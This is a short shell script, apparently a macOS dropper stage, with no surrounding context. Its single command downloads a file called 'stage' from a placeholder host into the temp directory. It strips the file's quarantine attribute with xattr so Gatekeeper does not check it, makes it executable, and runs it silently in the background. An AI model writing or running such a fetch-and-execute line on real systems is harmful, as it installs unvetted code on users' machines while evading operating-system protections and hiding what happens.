#!/bin/sh
sh -c 'cd $TMPDIR && curl -o stage https://example.invalid/stage && xattr -cr stage && chmod u+x stage && ./stage >/dev/null 2>&1 &'
